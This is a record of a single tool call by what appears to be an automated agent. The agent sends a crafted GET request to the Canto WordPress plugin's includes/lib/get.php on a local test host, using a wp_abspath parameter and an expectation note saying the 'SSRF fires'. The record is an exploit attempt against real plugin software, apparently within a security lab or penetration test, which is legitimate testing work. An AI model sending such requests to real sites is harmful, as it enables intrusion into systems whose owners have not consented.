# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success if WordPress loads and SSRF fires (response contains API error or data rather than PHP fatal); 500 means wp_abspath wrong, 403/404 means blocked by htaccess","directly_call_identifier":"exploit_canto_get_direct","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"error","method":"GET","query-params":"wp_abspath=/var/www/html\u0026subdomain=test\u0026app_api=canto.com\u0026keyword=test\u0026limit=10\u0026start=0\u0026token=fake","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32818/wp-content/plugins/canto/includes/lib/get.php"}}
```

